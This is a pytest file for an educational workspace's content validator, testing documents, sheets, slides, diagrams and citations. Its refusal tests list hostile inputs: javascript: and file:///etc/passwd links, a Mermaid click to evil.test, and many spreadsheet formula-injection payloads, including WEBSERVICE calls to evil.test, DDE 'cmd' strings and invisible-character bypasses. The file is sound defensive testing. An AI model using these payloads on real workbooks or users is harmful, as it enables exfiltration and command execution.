"""§16.2's structured content model: never HTML, never a rendered blob (§32.54).

Every property here is checked against `writer_content.validate`, the same boundary
`writer.py` and the Writer router both call before a write is accepted.
"""

from __future__ import annotations

import json
import uuid

import pytest
from pydantic import BaseModel

from eulen.services import diagrams
from eulen.workspace import writer
from eulen.workspace import writer_content as content
from eulen.workspace.models import DocumentRevision, EditorKind

DIAGRAM_BOUND = 20_000
"""`diagram_max_characters`'s default, which every write path passes."""


def _validate(kind: EditorKind, value: dict[str, object]) -> BaseModel:
    return content.validate(kind, value, diagram_max_characters=DIAGRAM_BOUND)


def test_a_doc_with_a_heading_and_a_paragraph_validates() -> None:
    parsed = _validate(
        EditorKind.DOC,
        {
            "blocks": [
                {"type": "heading", "level": 1, "text": "Introduction"},
                {"type": "paragraph", "runs": [{"text": "Hello, world."}]},
            ]
        },
    )
    assert isinstance(parsed, content.DocContent)
    assert len(parsed.blocks) == 2


def test_a_paragraph_run_may_carry_a_citation() -> None:
    chunk_id = uuid.uuid4()
    parsed = _validate(
        EditorKind.DOC,
        {
            "blocks": [
                {
                    "type": "paragraph",
                    "runs": [
                        {
                            "text": "a claim",
                            "citation": {"chunk_id": str(chunk_id), "quote": "a claim", "page": 3},
                        }
                    ],
                }
            ]
        },
    )
    assert isinstance(parsed, content.DocContent)
    found = content.citations_in(parsed)
    assert len(found) == 1
    assert found[0].chunk_id == chunk_id
    assert found[0].page == 3


@pytest.mark.parametrize(
    ("address", "kept"),
    [
        ("https://example.edu.jo/paper", "https://example.edu.jo/paper"),
        ("HTTP://example.edu.jo/paper", "HTTP://example.edu.jo/paper"),
        ("mailto:tutor@example.edu.jo", "mailto:tutor@example.edu.jo"),
        ("javascript:alert(1)", None),
        ("data:text/html;base64,PHNjcmlwdD4=", None),
        ("file:///etc/passwd", None),
        ("example.edu.jo/paper", None),
        ("", None),
        (None, None),
    ],
)
def test_a_run_keeps_only_the_link_schemes_a_reader_can_follow(
    address: str | None, kept: str | None
) -> None:
    """A run reaches a PDF as an `<a href>` and a DOCX as an external relationship, so the
    address survives only where it is a destination — `http`, `https` or `mailto`.

    **`Run`'s own validator does the filtering, not the producers.** A producer that decides
    whether an address is worth carrying calls `link_destination` too, but the model is what
    makes the rule unbypassable: any run built anywhere is filtered here."""
    assert content.Run(text="a source", link=address).link == kept


def test_a_sheet_holds_a_sparse_cell_map() -> None:
    parsed = _validate(
        EditorKind.SHEET,
        {"sheets": [{"name": "Sheet1", "cells": {"A1": {"value": "Total"}, "B1": {"value": 42}}}]},
    )
    assert isinstance(parsed, content.SheetContent)
    assert parsed.sheets[0].cells["B1"].value == 42


def test_slides_hold_titles_bullets_and_notes() -> None:
    parsed = _validate(
        EditorKind.SLIDES,
        {"slides": [{"title": "Overview", "bullets": ["Point one", "Point two"]}]},
    )
    assert isinstance(parsed, content.SlidesContent)
    assert parsed.slides[0].bullets == ("Point one", "Point two")


def test_a_decks_plain_text_holds_its_speaker_notes() -> None:
    """They are words the student wrote: a change to them alone is a change to the document."""
    slides = [
        {"title": "Cells", "bullets": ["They divide"], "notes": "Ask who has seen one."},
        {"title": "Phases"},
    ]
    assert content.plain_text_of(EditorKind.SLIDES, {"slides": slides}).splitlines() == [
        "[slide 1] Cells",
        "- They divide",
        "[notes] Ask who has seen one.",
        "[slide 2] Phases",
    ]


def test_a_diagram_block_carries_its_raw_specification_not_a_render() -> None:
    """§16.4.1: "a diagram-as-code artifact can be corrected by the student, diffed in
    `document_revisions`, and re-rendered — an image cannot." The block therefore stores
    text, and its validity is a separate concern (`diagrams.py`)."""
    parsed = _validate(
        EditorKind.DOC,
        {
            "blocks": [
                {"type": "diagram", "format": "mermaid", "spec": "flowchart TD\nA-->B"},
            ]
        },
    )
    assert isinstance(parsed, content.DocContent)
    assert isinstance(parsed.blocks[0], content.DiagramBlock)
    assert parsed.blocks[0].spec == "flowchart TD\nA-->B"


def test_wrong_content_for_the_kind_is_refused() -> None:
    """A sheet's content handed to a `doc` document must not silently coerce."""
    with pytest.raises(content.ContentValidationError):
        _validate(EditorKind.DOC, {"sheets": []})


def test_an_unknown_block_type_is_refused() -> None:
    with pytest.raises(content.ContentValidationError):
        _validate(EditorKind.DOC, {"blocks": [{"type": "video", "url": "x"}]})


def test_plain_text_flattens_blocks_and_skips_diagrams() -> None:
    parsed = _validate(
        EditorKind.DOC,
        {
            "blocks": [
                {"type": "heading", "level": 1, "text": "Title"},
                {"type": "paragraph", "runs": [{"text": "Body text."}]},
                {"type": "diagram", "format": "chart", "spec": CHART},
            ]
        },
    )
    assert isinstance(parsed, content.DocContent)
    flattened = content.plain_text(parsed)
    assert flattened == "Title\n\nBody text."


CHART = '{"kind": "bar", "categories": ["a", "b"], "series": [{"name": "n", "values": [1, 2]}]}'


@pytest.mark.parametrize(
    ("diagram", "reason"),
    [
        (
            {"format": "mermaid", "spec": 'flowchart TD\nA-->B\nclick A "https://evil.test"'},
            "disallowed construct",
        ),
        ({"format": "mermaid", "spec": "pie title Not a supported family"}, "directive"),
        ({"format": "chart", "spec": "{not json"}, "not valid JSON"),
        (
            {"format": "chart", "spec": '{"kind": "pie", "categories": ["a"], "series": []}'},
            "series",
        ),
    ],
)
def test_a_diagram_that_fails_validation_is_refused_with_its_position(
    diagram: dict[str, str], reason: str
) -> None:
    """§16.4.1: a malformed or unsafe specification never reaches a client — refused at the
    one boundary every write passes, naming which block failed and why."""
    with pytest.raises(content.ContentValidationError) as refused:
        _validate(
            EditorKind.DOC,
            {
                "blocks": [
                    {"type": "paragraph", "runs": [{"text": "before"}]},
                    {"type": "diagram", **diagram},
                ]
            },
        )
    assert str(refused.value).startswith("block 2:")
    assert reason in str(refused.value)


def test_a_refusal_says_where_and_what_without_the_words_at_fault() -> None:
    """The client was sent the validating library's own text: every problem, the person's words at
    each and a link to its documentation, 635 kilobytes for one document (2026-12-25)."""
    paragraph = {"type": "paragraph", "runs": [{"text": "my own words", "bold": "maybe"}]}
    with pytest.raises(content.ContentValidationError) as refused:
        _validate(EditorKind.DOC, {"blocks": [paragraph] * 1_500})

    message = str(refused.value)
    assert message.startswith("blocks.0.paragraph.runs.0.bold: ")
    assert "\n" not in message
    assert not any(held in message for held in ("my own words", "maybe", "://"))

    with pytest.raises(content.ContentValidationError) as refused:
        _validate(EditorKind.DOC, {"blocks": [{"type": "x" * 10_000}]})
    assert len(str(refused.value)) == diagrams.MAX_PROBLEM_CHARACTERS


def test_the_configured_bound_is_the_one_applied() -> None:
    spec = "flowchart TD\n" + "A-->B\n" * 50
    with pytest.raises(content.ContentValidationError, match="bound"):
        content.validate(
            EditorKind.DOC,
            {"blocks": [{"type": "diagram", "format": "mermaid", "spec": spec}]},
            diagram_max_characters=100,
        )


def test_a_slide_may_carry_one_diagram() -> None:
    parsed = _validate(
        EditorKind.SLIDES,
        {
            "slides": [
                {
                    "title": "Cycle",
                    "bullets": ["G1", "S"],
                    "diagram": {"format": "chart", "spec": CHART},
                },
                {"title": "No diagram"},
            ]
        },
    )

    assert isinstance(parsed, content.SlidesContent)
    assert parsed.slides[0].diagram == content.DiagramBlock(format="chart", spec=CHART)
    assert content.diagram_blocks(parsed) == {0: parsed.slides[0].diagram}


def test_a_slide_diagram_that_fails_validation_is_refused_with_its_slide() -> None:
    """The same boundary a document's diagrams pass, naming the slide that failed."""
    with pytest.raises(content.ContentValidationError) as refused:
        _validate(
            EditorKind.SLIDES,
            {
                "slides": [
                    {"title": "Fine"},
                    {
                        "title": "Unsafe",
                        "diagram": {"format": "mermaid", "spec": "graph TD\nclick A cb"},
                    },
                ]
            },
        )

    assert str(refused.value).startswith("slide 2:")


def test_every_documents_diagrams_are_found_by_position() -> None:
    doc = _validate(
        EditorKind.DOC,
        {
            "blocks": [
                {"type": "paragraph", "runs": [{"text": "x"}]},
                {"type": "diagram", "format": "chart", "spec": CHART},
            ]
        },
    )
    sheet = _validate(EditorKind.SHEET, {"sheets": [{"name": "S", "cells": {}}]})

    assert list(content.diagram_blocks(doc)) == [1]
    assert content.diagram_blocks(sheet) == {}


def test_a_bullet_list_requires_at_least_one_item() -> None:
    with pytest.raises(content.ContentValidationError):
        _validate(EditorKind.DOC, {"blocks": [{"type": "bullet_list", "items": []}]})


def _cited_run(chunk_id: uuid.UUID, text: str) -> dict[str, object]:
    return {"text": text, "citation": {"chunk_id": str(chunk_id), "quote": text}}


def test_a_citation_inside_a_list_item_is_found_like_one_in_a_paragraph() -> None:
    """The verifier and the exporters share one reading of where a citation can live: a list
    item's citation was printed in an export as a numbered source and never verified."""
    first, second = uuid.uuid4(), uuid.uuid4()
    parsed = _validate(
        EditorKind.DOC,
        {
            "blocks": [
                {"type": "paragraph", "runs": [_cited_run(first, "in a paragraph")]},
                {"type": "bullet_list", "items": [[_cited_run(second, "in a list")]]},
                {"type": "numbered_list", "items": [[{"text": "no citation here"}]]},
            ]
        },
    )
    assert isinstance(parsed, content.DocContent)

    assert [citation.chunk_id for citation in content.citations_in(parsed)] == [first, second]


def test_a_document_with_only_list_citations_still_reports_them() -> None:
    chunk_id = uuid.uuid4()
    parsed = _validate(
        EditorKind.DOC,
        {"blocks": [{"type": "numbered_list", "items": [[_cited_run(chunk_id, "only here")]]}]},
    )
    assert isinstance(parsed, content.DocContent)

    assert len(content.run_groups(parsed)) == 1
    assert [citation.chunk_id for citation in content.citations_in(parsed)] == [chunk_id]


def test_validation_stores_only_what_the_schema_knows() -> None:
    """An unknown key the model dropped must not reach the database or a later export."""
    parsed = _validate(
        EditorKind.DOC,
        {"blocks": [{"type": "paragraph", "runs": [{"text": "x"}], "zzz": 1}], "top": 2},
    )
    stored = content.serialise(parsed)
    assert "top" not in stored
    assert "zzz" not in stored["blocks"][0]


def test_serialise_keeps_what_the_schema_accepted_and_size_is_utf8_bytes() -> None:
    parsed = _validate(
        EditorKind.SHEET, {"sheets": [{"name": "S", "cells": {"A1": {"value": "مرحبا"}}}]}
    )
    stored = content.serialise(parsed)
    assert stored["sheets"][0]["cells"]["A1"]["value"] == "مرحبا"
    assert content.size_of(stored) == len(
        json.dumps(stored, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
    )


@pytest.mark.parametrize(
    "name",
    ["Q1/Q2", "a:b", "a[b]", "a*b", "a?b", "a\\b", "x" * 32, " leading", "trailing ", "'quote"],
)
def test_a_tab_name_office_forbids_is_refused(name: str) -> None:
    with pytest.raises(content.ContentValidationError):
        _validate(EditorKind.SHEET, {"sheets": [{"name": name, "cells": {}}]})


def test_two_tabs_may_not_share_a_name() -> None:
    with pytest.raises(content.ContentValidationError):
        _validate(
            EditorKind.SHEET,
            {"sheets": [{"name": "Data", "cells": {}}, {"name": "data", "cells": {}}]},
        )


def test_a_cell_reference_is_written_canonically() -> None:
    """The stored key is the key every export turns into coordinates, so a write names it in its
    canonical form — and a refusal says which form that is."""
    parsed = _validate(EditorKind.SHEET, {"sheets": [{"name": "S", "cells": {"B2": {"value": 1}}}]})
    assert isinstance(parsed, content.SheetContent)
    assert "B2" in parsed.sheets[0].cells

    with pytest.raises(content.ContentValidationError, match="B2"):
        _validate(EditorKind.SHEET, {"sheets": [{"name": "S", "cells": {"b2": {"value": 1}}}]})


@pytest.mark.parametrize("reference", ["foo", "A0", "XFE1", "A1048577", "1A", "", "A"])
def test_a_cell_reference_outside_the_grid_is_refused(reference: str) -> None:
    with pytest.raises(content.ContentValidationError):
        _validate(EditorKind.SHEET, {"sheets": [{"name": "S", "cells": {reference: {"value": 1}}}]})


def test_a_cell_value_may_not_carry_a_control_character() -> None:
    with pytest.raises(content.ContentValidationError):
        _validate(
            EditorKind.SHEET, {"sheets": [{"name": "S", "cells": {"A1": {"value": "a\x00b"}}}]}
        )


@pytest.mark.parametrize(
    "formula",
    [
        # Reach the network.
        'WEBSERVICE("http://evil.test")',
        'HYPERLINK("http://evil.test","x")',
        'IMAGE("http://evil.test")',
        'FILTERXML("<a/>","//a")',
        'IMPORTXML("http://evil.test","//a")',
        'IMPORTDATA("http://evil.test")',
        'IMPORTHTML("http://evil.test","table",1)',
        'IMPORTFEED("http://evil.test")',
        'IMPORTRANGE("http://evil.test","A1")',
        'STOCKHISTORY("MSFT",1,2)',
        # Reach the shell or another process.
        'CALL("kernel32","x")',
        'EXEC("cmd")',
        'REGISTER.ID("x","y")',
        "cmd|' /C calc'!A0",
        'DDE("cmd","x")',
        'RTD("prog","srv","topic")',
        "cmd|topic!item",
        "cmd | 'calc' ! A0",
        # Read another workbook, or run a macro kept in one.
        "[book.xlsx]Sheet1!A1",
        "'[book.xlsx]Sheet 1'!$A$1",
        r"'C:\files\book.xlsx'!name",
        r"\\evil.test\share\book.xlsx!name",
        "'https://evil.test/book.xlsx'!name",
        "[book.xlsm]!run()",
        "'https://evil.test/[book.xlsm]S'!run(1)",
        # Behind a tab's name or a range's first cell, and handed to a function that calls it.
        'Sheet1!WEBSERVICE("http://evil.test")',
        'A1:WEBSERVICE("http://evil.test")',
        'A1 WEBSERVICE("http://evil.test")',
        "MAP(A1:A3,_xleta.WEBSERVICE)",
        # Nested inside a safe call, and behind the prefixes Excel adds itself.
        'SUM(A1,HYPERLINK("http://evil.test"))',
        'IF(A1>0,WEBSERVICE("http://x"),0)',
        '_xlfn.WEBSERVICE("http://evil.test")',
        '_xlws.DDE("cmd")',
        '@HYPERLINK("http://evil.test")',
        # Spacing and invisible characters, which Excel's lexer ignores around a name — the
        # bypass that a name check reading `openpyxl`'s tokens alone let through.
        'WEBSERVICE ("http://evil.test")',
        'WEBSERVICE\t("http://evil.test")',
        'WEBSERVICE\n("http://evil.test")',
        "WEBSERVICE" + chr(0x200B) + '("http://evil.test")',
        "WEBSERVICE" + chr(0x00AD) + '("http://evil.test")',
        "WEBSERVICE" + chr(0x3000) + '("http://evil.test")',
        '_xlfn. _xlws. WEBSERVICE ("http://evil.test")',
        '_xlfn._xlws.WEBSERVICE("http://evil.test")',
        '@@WEBSERVICE("http://evil.test")',
        'IF(A1>0, HYPERLINK ("http://evil.test"), 0)',
        '\'a"b\'!A1+WEBSERVICE ("http://evil.test")',
        # A character XML refuses, which the writer removes before saving: checked on the
        # stored spelling it was a name the check never read, written back as the real call.
        "WEB" + chr(0xFFFE) + 'SERVICE("http://evil.test")',
        "WEB" + chr(0xFFFF) + 'SERVICE("http://evil.test")',
        # Nothing to vet.
        "",
        "   ",
    ],
)
def test_a_formula_that_reaches_out_or_cannot_be_parsed_is_refused(formula: str) -> None:
    """A control that only understands the inputs it was shown is not a control: an
    unparseable formula fails closed (§16.2, §16.4)."""
    with pytest.raises(content.ContentValidationError):
        _validate(
            EditorKind.SHEET, {"sheets": [{"name": "S", "cells": {"A1": {"formula": formula}}}]}
        )


@pytest.mark.parametrize(
    "formula",
    [
        # Ordinary arithmetic and the functions a study sheet actually uses.
        "SUM(B1:B9)",
        "SUM(A1,MAX(B1,C1))",
        'IF(A1>0,"yes","no")',
        "VLOOKUP(A1,B1:C9,2,FALSE)",
        "AVERAGE(B2:B10)",
        "ROUND(A1,2)",
        "A1+B1*2",
        "100*(1+0.15)",
        "SUM (A1, B1)",
        "SUM(A1:INDEX(A1:A9,5))",
        # Another tab, whose name may hold what means something outside it.
        "'My tab'!A1:B2",
        "'It''s | mine'!A1",
        "SUM(Sheet1:Sheet3!A1)",
        "A1:B2 'My tab'!B1:C3",
        # A value named like a refused function calls nothing.
        "LET(call,A1,call*2)",
        'A1&" x"',
        'CONCATENATE("a","b")',
        'TEXT(A1,"0.00")',
        # Numbers, including the negative and exponent forms a CSV or a paste produces.
        "-5",
        "1e5",
        # Text that merely *contains* something dangerous is text, not a call — the reason this
        # is tokenised rather than pattern-matched.
        '="WEBSERVICE and [brackets] and | pipes"',
        '="=HYPERLINK(x)"',
    ],
)
def test_a_legitimate_formula_is_accepted_and_preserved(formula: str) -> None:
    parsed = _validate(
        EditorKind.SHEET, {"sheets": [{"name": "S", "cells": {"A1": {"formula": formula}}}]}
    )
    assert isinstance(parsed, content.SheetContent)
    assert parsed.sheets[0].cells["A1"].formula == formula


def test_the_validator_is_the_one_the_gate_uses() -> None:
    """The write gate's cell check (`check_sheet`) delegates to it, and the export's
    `is_dangerous_formula` is its refusal — one rule, so a formula the gate would refuse is one
    the export writes as text rather than a second, weaker reading of the same question."""
    assert content.validate_formula("SUM(A1:A9)") == "SUM(A1:A9)"
    with pytest.raises(ValueError):
        content.validate_formula('WEBSERVICE("http://evil.test")')
    assert content.is_dangerous_formula('WEBSERVICE("http://evil.test")') is True
    assert content.is_dangerous_formula("SUM(A1:A9)") is False


# ------------------------------------------------ what a partly accepted proposal may hold ---


def _paragraph(text: str) -> dict[str, object]:
    return {"type": "paragraph", "runs": [{"text": text}]}


def test_a_doc_composed_of_the_documents_blocks_and_the_proposals_is_its_own() -> None:
    """The unit is a block, compared by value: moving one, dropping one, and taking one from each
    side is composition; a block sent with its defaults written out is the same block."""
    stored = _validate(EditorKind.DOC, {"blocks": [_paragraph("Mine."), _paragraph("Kept.")]})
    proposed = _validate(EditorKind.DOC, {"blocks": [_paragraph("Eulen's."), _paragraph("Kept.")]})
    accepted = _validate(
        EditorKind.DOC,
        {
            "blocks": [
                {"type": "paragraph", "runs": [{"text": "Kept.", "bold": False}]},
                _paragraph("Eulen's."),
                _paragraph("Mine."),
            ]
        },
    )

    assert content.foreign_unit(accepted, stored, proposed) is None


def test_a_block_neither_side_holds_is_named() -> None:
    stored = _validate(EditorKind.DOC, {"blocks": [_paragraph("Mine.")]})
    proposed = _validate(EditorKind.DOC, {"blocks": [_paragraph("Eulen's.")]})
    accepted = _validate(
        EditorKind.DOC, {"blocks": [_paragraph("Mine."), _paragraph("Eulen's, reworded.")]}
    )

    assert content.foreign_unit(accepted, stored, proposed) == "block 2"


def test_a_deck_is_composed_by_slide() -> None:
    stored = _validate(EditorKind.SLIDES, {"slides": [{"title": "One"}, {"title": "Two"}]})
    proposed = _validate(EditorKind.SLIDES, {"slides": [{"title": "One", "bullets": ["New"]}]})

    taken = _validate(EditorKind.SLIDES, {"slides": [{"title": "One", "bullets": ["New"]}]})
    invented = _validate(EditorKind.SLIDES, {"slides": [{"title": "Three"}]})

    assert content.foreign_unit(taken, stored, proposed) is None
    assert content.foreign_unit(invented, stored, proposed) == "slide 1"


def test_a_sheet_is_composed_by_cell_and_only_of_tabs_a_side_has() -> None:
    stored = _validate(
        EditorKind.SHEET, {"sheets": [{"name": "Data", "cells": {"A1": {"value": 1}}}]}
    )
    proposed = _validate(
        EditorKind.SHEET,
        {"sheets": [{"name": "Data", "cells": {"A1": {"value": 2}, "B1": {"value": 3}}}]},
    )

    mixed = _validate(
        EditorKind.SHEET,
        {"sheets": [{"name": "Data", "cells": {"A1": {"value": 1}, "B1": {"value": 3}}}]},
    )
    changed_cell = _validate(
        EditorKind.SHEET, {"sheets": [{"name": "Data", "cells": {"A1": {"value": 9}}}]}
    )
    new_tab = _validate(EditorKind.SHEET, {"sheets": [{"name": "Other", "cells": {}}]})

    assert content.foreign_unit(mixed, stored, proposed) is None
    assert content.foreign_unit(changed_cell, stored, proposed) == "cell A1 of tab 'Data'"
    assert content.foreign_unit(new_tab, stored, proposed) == "tab 'Other'"


def test_a_sheet_keeps_cells_from_each_side_and_drops_one_the_proposal_removed() -> None:
    stored = _validate(
        EditorKind.SHEET,
        {
            "sheets": [
                {
                    "name": "Data",
                    "cells": {"A1": {"value": 1}, "B1": {"value": 2}, "C1": {"value": 3}},
                }
            ]
        },
    )
    proposed = _validate(
        EditorKind.SHEET,
        {"sheets": [{"name": "Data", "cells": {"A1": {"value": 10}, "B1": {"value": 20}}}]},
    )
    accepted = _validate(
        EditorKind.SHEET,
        {"sheets": [{"name": "Data", "cells": {"A1": {"value": 1}, "B1": {"value": 20}}}]},
    )

    assert content.foreign_unit(accepted, stored, proposed) is None


def test_a_deck_keeps_one_slide_from_each_side() -> None:
    stored = _validate(EditorKind.SLIDES, {"slides": [{"title": "One"}, {"title": "Two"}]})
    proposed = _validate(
        EditorKind.SLIDES,
        {"slides": [{"title": "One", "bullets": ["New"]}, {"title": "Two", "bullets": ["Also"]}]},
    )
    accepted = _validate(
        EditorKind.SLIDES, {"slides": [{"title": "One"}, {"title": "Two", "bullets": ["Also"]}]}
    )

    assert content.foreign_unit(accepted, stored, proposed) is None


def test_a_whole_float_and_the_equal_int_are_one_cell_value() -> None:
    """A browser cannot keep `5.0` apart from `5`: a cell stored or proposed as `5.0` and sent back
    as `5` is the same cell. A boolean is never the number it would equal, and a fraction stays
    a fraction."""
    stored = _validate(
        EditorKind.SHEET,
        {"sheets": [{"name": "Data", "cells": {"A1": {"value": 5.0}, "C1": {"value": True}}}]},
    )
    proposed = _validate(
        EditorKind.SHEET,
        {"sheets": [{"name": "Data", "cells": {"B1": {"value": 2}, "D1": {"value": 1.5}}}]},
    )

    sent_back = _validate(
        EditorKind.SHEET,
        {
            "sheets": [
                {
                    "name": "Data",
                    "cells": {
                        "A1": {"value": 5},
                        "B1": {"value": 2.0},
                        "C1": {"value": True},
                        "D1": {"value": 1.5},
                    },
                }
            ]
        },
    )
    as_number = _validate(
        EditorKind.SHEET, {"sheets": [{"name": "Data", "cells": {"C1": {"value": 1}}}]}
    )
    rounded = _validate(
        EditorKind.SHEET, {"sheets": [{"name": "Data", "cells": {"D1": {"value": 2}}}]}
    )

    assert content.foreign_unit(sent_back, stored, proposed) is None
    assert content.foreign_unit(as_number, stored, proposed) == "cell C1 of tab 'Data'"
    assert content.foreign_unit(rounded, stored, proposed) == "cell D1 of tab 'Data'"


def test_what_counts_as_a_change_to_stored_content() -> None:
    """A boolean is not the number Python calls it equal to; a whole float is the int it equals,
    and the order keys are written in says nothing."""

    def holding(value: object) -> dict[str, object]:
        return {"sheets": [{"name": "Data", "cells": {"A1": {"value": value}}}]}

    assert content.differs(holding(1), holding(True))
    assert content.differs(holding(False), holding(0))
    assert content.differs(holding(1), holding(2))
    assert not content.differs(holding(1), holding(1.0))
    assert not content.differs({"a": 1, "b": [2]}, {"b": [2], "a": 1})


def _revision(lines: list[str]) -> DocumentRevision:
    """A document of these lines, a thousand to a code block."""
    blocks = [
        {"type": "code", "text": "\n".join(lines[start : start + 1_000])}
        for start in range(0, len(lines), 1_000)
    ]
    return DocumentRevision(id=uuid.uuid4(), content={"blocks": blocks})


def test_a_long_document_with_one_changed_line_is_compared() -> None:
    lines = [f"line {number}" for number in range(20_000)]
    before, after = _revision(lines), _revision([*lines[:9_000], "changed", *lines[9_001:]])
    assert "\n+changed" in writer._unified(EditorKind.DOC, before, after)


@pytest.mark.parametrize("distinct", [150, 10_000])
def test_a_comparison_that_would_run_for_minutes_is_refused(distinct: int) -> None:
    """Every other line changed, between lines that repeat and between lines that do not."""
    before, after = (
        _revision([line for n in range(10_000) for line in (f"line {n % distinct}", changed)])
        for changed in ("before", "after")
    )
    with pytest.raises(content.ContentTooLargeError):
        writer._unified(EditorKind.DOC, before, after)
